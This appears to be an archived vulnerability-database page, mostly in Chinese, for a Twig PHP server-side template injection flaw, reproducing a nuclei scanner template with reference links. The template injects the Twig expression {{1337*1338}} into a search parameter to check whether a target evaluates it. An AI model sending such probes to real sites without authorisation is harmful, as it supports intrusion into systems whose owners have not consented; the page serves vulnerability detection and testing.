---
title: 'twig-php-ssti: Twig PHP <2.4.4 template engine - SSTI'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Twig PHP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/twig-php-ssti.yaml
biupoc_url: https://poc.biu.life/ti/xOTk4CZ6CtKGURYUrh8xyTUq0acUFo1UJqG3rUuaQVcX3DsF0MoV0JNI9wOKL0-L8nakkohFzM_iwFubIephHrcHjwQaHldNV6ps
references:
- https://www.exploit-db.com/exploits/44102
- https://beaglesecurity.com/blog/vulnerability/twig-php-template-engine-ssti.html
- https://s4e.io/tools/twig-php-server-side-template-injection
- https://security.snyk.io/vuln/SNYK-PHP-TWIGTWIG-72239
- https://www.cvedetails.com/cve/CVE-2018-13818/
- https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Template%20Injection/PHP/
- https://portswigger.net/research/server-side-template-injection
- https://heapcreate.com/posts/understanding_ssti/
- https://github.com/getgrav/grav/security/advisories/GHSA-2m7x-c7px-hp58
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/out-of-band-code-execution-via-ssti-php-twig
---

# twig-php-ssti: Twig PHP <2.4.4 template engine - SSTI

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xOTk4CZ6CtKGURYUrh8xyTUq0acUFo1UJqG3rUuaQVcX3DsF0MoV0JNI9wOKL0-L8nakkohFzM_iwFubIephHrcHjwQaHldNV6ps) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Twig PHP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A vulnerability in Twig PHP allows remote attackers to cause the product to execute arbitrary commands via an SSTI vulnerability.

## PoC

```yaml
id: twig-php-ssti

info:
  name: Twig PHP <2.4.4 template engine - SSTI
  author: madrobot
  severity: high
  description: A vulnerability in Twig PHP allows remote attackers to cause the product to execute arbitrary commands via an SSTI vulnerability.
  metadata:
    max-request: 1
  tags: php,ssti,twig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/search?search_key=%7B%7B1337*1338%7D%7D"

    skip-variables-check: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "1788906"

      - type: status
        status:
          - 404
        negative: true
# digest: 4b0a00483046022100a92972d31cf2519de4efef3f7b48faaa31f81c6dad00eb85a6c6801dd5003f05022100dda8d230bccd48ae64bbfdeb2a5318d893f497ba9d082c3de7faa9d16c5e63b6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_twig-php-ssti-twig-php-2-4-4-template-engine-ssti.yaml`](../../pocs/2025/2025_twig-php-ssti-twig-php-2-4-4-template-engine-ssti.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/twig-php-ssti.yaml
- https://www.exploit-db.com/exploits/44102
- https://beaglesecurity.com/blog/vulnerability/twig-php-template-engine-ssti.html
- https://s4e.io/tools/twig-php-server-side-template-injection
- https://security.snyk.io/vuln/SNYK-PHP-TWIGTWIG-72239
- https://www.cvedetails.com/cve/CVE-2018-13818/
- https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Template%20Injection/PHP/
- https://portswigger.net/research/server-side-template-injection
- https://heapcreate.com/posts/understanding_ssti/
- https://github.com/getgrav/grav/security/advisories/GHSA-2m7x-c7px-hp58
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/out-of-band-code-execution-via-ssti-php-twig
